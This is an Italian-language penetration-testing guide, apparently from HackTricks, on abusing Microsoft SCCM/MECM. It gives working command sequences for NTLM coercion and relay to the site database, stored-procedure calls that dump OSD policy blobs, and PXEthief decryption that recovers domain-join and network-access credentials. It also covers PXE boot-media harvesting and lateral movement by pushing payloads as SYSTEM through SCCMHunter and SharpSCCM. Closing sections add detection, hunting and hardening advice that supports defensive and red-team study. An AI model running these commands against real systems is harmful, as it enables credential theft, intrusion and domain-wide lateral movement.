# <span class="translation-source-anchor" id="sccm--mecm-abuse-policy-secrets-and-client-execution"></span>Abuso di SCCM / MECM: segreti delle policy ed esecuzione sui client

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tldr"></span>In breve
Costringendo un **Management Point (MP) di System Center Configuration Manager (SCCM)** ad autenticarsi tramite SMB/RPC e **inoltrando** quell’account computer NTLM al **database del sito (MSSQL)** , si ottengono i privilegi `smsdbrole_MP` / `smsdbrole_MPUserSvc`.  Questi ruoli consentono di richiamare una serie di stored procedure che espongono i blob delle policy di **distribuzione del sistema operativo (OSD)** (credenziali dell’account di accesso alla rete, variabili della sequenza di attività e così via).  I blob sono codificati in esadecimale/crittografati, ma possono essere decodificati e decrittografati con **PXEthief**, rivelando segreti in chiaro.<sup>[[2]](#references)</sup>

Flusso di attacco in breve:
1. Individuare MP e DB del sito ↦ endpoint HTTP non autenticato `/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA`.
2. Avviare `ntlmrelayx.py -t mssql://<SiteDB> -ts -socks`.
3. Costringere l’MP ad autenticarsi usando **PetitPotam**, PrinterBug, DFSCoerce, ecc.
4. Connettersi tramite il proxy SOCKS con `mssqlclient.py -windows-auth` usando l’account **<DOMAIN>\\<MP-host>$** inoltrato.
5. Execute:
   * `use CM_<SiteCode>`
   * `exec MP_GetMachinePolicyAssignments N'<UnknownComputerGUID>',N''`
   * `exec MP_GetPolicyBody N'<PolicyID>',N'<Version>'`   (oppure `MP_GetPolicyBodyAfterAuthorization`)
6. Rimuovere il BOM `0xFFFE`, `xxd -r -p` → XML  → `python3 pxethief.py 7 <hex>`.

Si recuperano segreti come `OSDJoinAccount/OSDJoinPassword`, `NetworkAccessUsername/Password` e così via, senza interagire con PXE o i client.<sup>[[1]](#references)[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-enumerating-unauthenticated-mp-endpoints"></span>1. Enumerazione degli endpoint MP non autenticati
L’estensione ISAPI **GetAuth.dll** dell’MP espone diversi parametri che non richiedono autenticazione (a meno che il sito non sia solo PKI):<sup>[[1]](#references)</sup>

| Parametro | Scopo |
|-----------|---------|
| `MPKEYINFORMATIONMEDIA` | Restituisce la chiave pubblica del certificato di firma del sito e i GUID dei dispositivi **All Unknown Computers** *x86* / *x64* . |
| `MPLIST` | Elenca tutti i Management Point del sito. |
| `SITESIGNCERT` | Restituisce il certificato di firma del Primary Site (consente di identificare il server del sito senza LDAP). |

Recuperare i GUID che fungeranno da **clientID** per le successive query al DB:
```bash
curl http://MP01.contoso.local/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA | xmllint --format -
```

---

## <span class="translation-source-anchor" id="2-relay-the-mp-machine-account-to-mssql"></span>2. Inoltrare l’account computer dell’MP a MSSQL
```bash
# 1. Start the relay listener (SMB→TDS)                              
ntlmrelayx.py -ts -t mssql://10.10.10.15 -socks -smb2support

# 2. Trigger authentication from the MP (PetitPotam example)
python3 PetitPotam.py 10.10.10.20 10.10.10.99 \
       -u alice -p P@ssw0rd! -d CONTOSO -dc-ip 10.10.10.10
```
Quando scatta la coercizione, dovrebbe apparire qualcosa del genere:
```
[*] Authenticating against mssql://10.10.10.15 as CONTOSO/MP01$ SUCCEED
[*] SOCKS: Adding CONTOSO/MP01$@10.10.10.15(1433)
```

---

## <span class="translation-source-anchor" id="3-identify-osd-policies-via-stored-procedures"></span>3. Identificare le policy OSD tramite stored procedure
Connettiti tramite il proxy SOCKS (porta 1080 per impostazione predefinita):<sup>[[1]](#references)</sup>
```bash
proxychains mssqlclient.py CONTOSO/MP01$@10.10.10.15 -windows-auth
```
Passa al DB **CM_<SiteCode>** (usa il codice sito a 3 cifre, ad es. `CM_001`).

### <span class="translation-source-anchor" id="31--find-unknown-computer-guids-optional"></span>3.1  Trova i GUID dei computer sconosciuti (facoltativo)
```sql
USE CM_001;
SELECT SMS_Unique_Identifier0
FROM dbo.UnknownSystem_DISC
WHERE DiscArchKey = 2; -- 2 = x64, 0 = x86
```

### <span class="translation-source-anchor" id="32--list-assigned-policies"></span>3.2  Elenca i criteri assegnati
```sql
EXEC MP_GetMachinePolicyAssignments N'e9cd8c06-cc50-4b05-a4b2-9c9b5a51bbe7', N'';
```
Ogni riga contiene `PolicyAssignmentID`, `Body` (esadecimale), `PolicyID`, `PolicyVersion`.

Concentrati sui criteri:
* **NAAConfig**  – credenziali dell'account di accesso alla rete
* **TS_Sequence** – variabili della sequenza di attività (OSDJoinAccount/Password)
* **CollectionSettings** – Può contenere account da eseguire

### <span class="translation-source-anchor" id="33--retrieve-full-body"></span>3.3  Recupera il corpo completo
Se hai già `PolicyID` e `PolicyVersion`, puoi ignorare il requisito di clientID usando:
```sql
EXEC MP_GetPolicyBody N'{083afd7a-b0be-4756-a4ce-c31825050325}', N'2.00';
```
> IMPORTANTE: in SSMS aumenta “Numero massimo di caratteri recuperati” (>65535), altrimenti il blob verrà troncato.

---

## <span class="translation-source-anchor" id="4-decode--decrypt-the-blob"></span>4. Decodifica e decritta il blob
```bash
# Remove the UTF-16 BOM, convert from hex → XML
echo 'fffe3c003f0078…' | xxd -r -p > policy.xml

# Decrypt with PXEthief (7 = decrypt attribute value)
python3 pxethief.py 7 $(xmlstarlet sel -t -v "//value/text()" policy.xml)
```
Esempio di segreti recuperati:
```
OSDJoinAccount : CONTOSO\\joiner
OSDJoinPassword: SuperSecret2025!
NetworkAccessUsername: CONTOSO\\SCCM_NAA
NetworkAccessPassword: P4ssw0rd123
```

---

## <span class="translation-source-anchor" id="5-relevant-sql-roles--procedures"></span>5. Ruoli e procedure SQL pertinenti
Dopo il relay, l'accesso viene mappato a:<sup>[[1]](#references)</sup>
* `smsdbrole_MP`
* `smsdbrole_MPUserSvc`

Questi ruoli espongono decine di autorizzazioni EXEC; quelle principali usate in questo attacco sono:

| Procedura archiviata | Scopo |
|------------------|---------|
| `MP_GetMachinePolicyAssignments` | Elenca i criteri applicati a un `clientID`. |
| `MP_GetPolicyBody` / `MP_GetPolicyBodyAfterAuthorization` | Restituisce il corpo completo del criterio. |
| `MP_GetListOfMPsInSiteOSD` | Restituito dal percorso `MPKEYINFORMATIONMEDIA`. |

Puoi esaminare l'elenco completo con:
```sql
SELECT pr.name
FROM   sys.database_principals AS dp
JOIN   sys.database_permissions AS pe ON pe.grantee_principal_id = dp.principal_id
JOIN   sys.objects AS pr ON pr.object_id = pe.major_id
WHERE  dp.name IN ('smsdbrole_MP','smsdbrole_MPUserSvc')
  AND  pe.permission_name='EXECUTE';
```

---

## <span class="translation-source-anchor" id="6-pxe-boot-media-harvesting-sharppxe"></span>6. Raccolta di supporti di avvio PXE (SharpPXE)
* **Risposta PXE su UDP/4011**: invia una richiesta di avvio PXE a un punto di distribuzione configurato per PXE. La risposta proxyDHCP rivela percorsi di avvio come `SMSBoot\\x64\\pxe\\variables.dat` (configurazione crittografata) e `SMSBoot\\x64\\pxe\\boot.bcd`, oltre a un blob di chiavi crittografato facoltativo.<sup>[[4]](#references)</sup>
* **Recupera gli artefatti di avvio tramite TFTP**: usa i percorsi restituiti per scaricare `variables.dat` tramite TFTP (senza autenticazione). Il file è piccolo (pochi KB) e contiene le variabili multimediali crittografate.
* **Decifra o recupera la password**:
  - Se la risposta include la chiave di decifratura, passala a **SharpPXE** per decifrare direttamente `variables.dat`.
  - Se non viene fornita alcuna chiave (supporto PXE protetto da una password personalizzata), SharpPXE genera un hash **compatibile con Hashcat** `$sccm$aes128$...` per il recupero offline della password. Dopo averla recuperata, decifra il file.
* **Analizza l'XML decifrato**: le variabili in chiaro contengono metadati della distribuzione SCCM (**URL del Management Point**, **codice del sito**, GUID dei supporti e altri identificatori). SharpPXE li analizza e stampa un comando **SharpSCCM** pronto all'uso, con i parametri GUID/PFX/sito già compilati per le attività successive.
* **Requisiti**: è sufficiente la raggiungibilità di rete del listener PXE (UDP/4011) e di TFTP; non sono necessari privilegi di amministratore locale.

---

## <span class="translation-source-anchor" id="7-sccm-client-execution-for-lateral-movement"></span>7. Esecuzione del client SCCM per il movimento laterale

Si tratta dell'**abuso di autorità di distribuzione legittima**, non di una vulnerabilità SCCM senza autenticazione: l'operatore deve già disporre di un ruolo che consenta di distribuire applicazioni o creare/approvare script client (oppure controllare un componente/account con tali autorizzazioni). L'esecuzione risultante può avvenire come utente connesso oppure come `SYSTEM`, rendendo un piano di controllo SCCM compromesso uno strumento di movimento laterale ad alto impatto.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="client-scripts-with-sccmhunter"></span>Script client con SCCMHunter

Dopo esserti connesso al server del sito con [SCCMHunter](https://github.com/garrettfoster13/sccmhunter), risolvi il target nel relativo ID risorsa SCCM, accedi al suo contesto e invia uno script PowerShell. Lo strumento può creare, approvare, eseguire, recuperare il risultato e rimuovere lo script SCCM temporaneo; nei siti che impediscono agli autori di approvare i propri script sono necessarie credenziali di approvazione separate.<sup>[[6]](#references)[[7]](#references)</sup>

```bash
python3 sccmhunter.py admin -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ip <SITE_SERVER>
() C:\ >> get_device <TARGET>
() (C:\) >> interact <RESOURCE_ID>
(<RESOURCE_ID>) (C:\) >> script /path/to/payload.ps1
```

La consueta gerarchia dei processi lato client è `CcmExec.exe -> PowerShell.exe`. Se lo script scrive tramite `$env:USERPROFILE` e il risultato finisce sotto `C:\Windows\System32\config\systemprofile`, il contesto di esecuzione selezionato era `SYSTEM`.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="application-deployment-with-sharpsccm"></span>Distribuzione di applicazioni con SharpSCCM

[SharpSCCM](https://github.com/Mayyhem/SharpSCCM) può creare un'applicazione/una distribuzione temporanea per un dispositivo ed eseguire un comando, un percorso locale o un percorso UNC. `-s` seleziona il contesto `SYSTEM`; senza questa opzione, `exec` usa per impostazione predefinita l'utente connesso. Il percorso deve essere già raggiungibile dal target/contesto selezionato.<sup>[[5]](#references)[[7]](#references)</sup>

```powershell
SharpSCCM.exe exec -d <TARGET_DEVICE> -p C:\Temp\payload.exe -s
```

L'esecuzione tramite applicazione ha una gerarchia dei processi diversa da quella della funzionalità degli script client. `CcmExec.exe` riceve i criteri e usa `CITaskMgr.dll` per inviare una richiesta WMI locale asincrona; il processo `WmiPrvSE.exe` già in esecuzione, che ospita il provider SCCM, crea il processo. Di conseguenza, un rilevatore limitato a `CcmExec.exe -> PowerShell.exe` non rileva l'esecuzione tramite distribuzione di applicazioni.<sup>[[7]](#references)[[8]](#references)</sup>

```text
CcmExec.exe
  -> CITaskMgr.dll
  -> root\CCM\CIModels:CCM_AppDeliveryType.EnforceApp
  -> IWbemServices::ExecMethodAsync

WmiPrvSE.exe
  -> AppProvider.dll -> ScriptHandler.dll -> AppExcnLib.dll
  -> ccmcore.dll!CcmCreateProcessEx / CcmCreateProcessAsUserEx
  -> CreateProcessW / CreateProcessAsUserW
  -> deployed process
```

La richiesta contiene `AppDeliveryTypeId`, `Revision`, `ContentPath`, `ActionType`, `UserSid` e `SessionId`. `AppProvider.dll` legge questi valori, risolve il synclet di distribuzione e raggiunge `AppExcnLib.dll!CAppExecutionLibrary_RunCmdAsUser`; il wrapper SCCM in `ccmcore.dll` crea quindi il processo. Questo spiega perché `WmiPrvSE.exe`, anziché `CcmExec.exe`, viene registrato come processo padre del payload.<sup>[[7]](#references)</sup>

> **Suggerimento per il reverse engineering:** in una chiamata COM a 64 bit decompilata come `(**(code **)(*services + 0xc8))(services, ...)`, dividi l'offset in byte per la dimensione del puntatore: `0xc8 / 8 = 25`. La mappatura dello slot 25 in `IWbemServices` identifica `ExecMethodAsync`, che restituisce immediatamente mentre WMI inoltra la richiesta al provider.<sup>[[7]](#references)[[8]](#references)</sup>

### <span class="translation-source-anchor" id="hunting-application-and-package-execution"></span>Ricerca di minacce nell’esecuzione di applicazioni e pacchetti

Correlate i **caricamenti dei moduli con la creazione dei processi**, anziché basarvi soltanto sui nomi dei processi padre. Con la telemetria Sysmon Image Load abilitata, individuate le istanze di `WmiPrvSE.exe` che caricano `C:\Windows\CCM\AppProvider.dll`, quindi unite il `ProcessGuid` di quel processo agli eventi di creazione dei processi successivi il cui `ParentProcessGuid` corrisponde. Raggruppate l’immagine figlia e la riga di comando nei diversi endpoint: un payload osservato su pochi client soltanto merita la priorità rispetto a un comune launcher di distribuzione. La rarità è un’euristica, non una prova: esistono distribuzioni legittime una tantum e un avversario può distribuire su larga scala.<sup>[[7]](#references)</sup>

Tenete conto di questi punti ciechi durante la definizione della baseline:<sup>[[7]](#references)</sup>

- Un’applicazione x86 potrebbe generare `WmiPrvSE.exe -> C:\Windows\CCM\Ccm32BitLauncher.exe -> application` anziché un processo figlio diretto dell’applicazione.
- Una distribuzione di **pacchetti** può ignorare del tutto `WmiPrvSE.exe`: `CcmExec.exe -> Ccm32BitLauncher.exe -> package payload`.
- Una distribuzione di applicazioni può avviare intenzionalmente PowerShell, generando `WmiPrvSE.exe -> PowerShell.exe`; la registrazione dei blocchi di script di PowerShell (ID evento `4104`) resta utile per recuperare il contenuto degli script.

Sui client, raccogliete `C:\Windows\CCM\Logs\AppEnforce.log` per i dettagli sull’applicazione delle installazioni/disinstallazioni delle applicazioni. `execmgr.log` registra invece i pacchetti e le sequenze di attività: acquisite entrambi i log quando cercate minacce nei percorsi di distribuzione di applicazioni e pacchetti.<sup>[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="8-detection--hardening"></span>8. Rilevamento e rafforzamento della sicurezza
1. **Monitorate gli accessi degli MP** – qualsiasi account computer MP che accede da un IP diverso da quello del proprio host ≈ relay.<sup>[[1]](#references)</sup>
2. Abilitate la **protezione estesa per l’autenticazione (EPA)** nel database del sito (`PREVENT-14`).
3. Disabilitate NTLM se inutilizzato, applicate la firma SMB e limitate RPC (
   stesse mitigazioni usate contro `PetitPotam`/`PrinterBug`).
4. Rafforzate le comunicazioni tra MP e DB con IPSec / TLS reciproco.
5. **Limitate l’esposizione PXE** – filtrate UDP/4011 e TFTP tramite firewall, consentendoli solo nelle VLAN attendibili; richiedete password PXE e generate avvisi per i download TFTP di `SMSBoot\\*\\pxe\\variables.dat`.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="see-also"></span>Vedi anche
* Nozioni fondamentali sui relay NTLM:
  
{{#ref}}
  ../ntlm/README.md
  {{#endref}}

* Abuso di MSSQL e post-sfruttamento:
  
{{#ref}}
  abusing-ad-mssql.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>Riferimenti
- [1] [Vorrei parlare con il vostro responsabile: furto di segreti tramite relay dei Management Point](https://specterops.io/blog/2025/07/15/id-like-to-speak-to-your-manager-stealing-secrets-with-management-point-relays/)
- [2] [PXEthief](https://github.com/MWR-CyberSec/PXEThief)
- [3] [Misconfiguration Manager – ELEVATE-4 e ELEVATE-5](https://github.com/subat0mik/Misconfiguration-Manager)
- [4] [SharpPXE](https://github.com/leftp/SharpPXE)
- [5] [SharpSCCM](https://github.com/Mayyhem/SharpSCCM)
- [6] [SCCMHunter](https://github.com/garrettfoster13/sccmhunter)
- [7] [Come smascherare l'esecuzione delle applicazioni SCCM](https://specterops.io/blog/2026/09/10/unmasking-sccm-application-execution/)
- [8] [Metodo IWbemServices::ExecMethodAsync](https://learn.microsoft.com/en-us/windows/win32/api/wbemcli/nf-wbemcli-iwbemservices-execmethodasync)
- [9] [Riferimento ai file di log - Configuration Manager](https://learn.microsoft.com/en-us/intune/configmgr/core/plan-design/hierarchy/log-files)

{{#include ../../banners/hacktricks-training.md}}
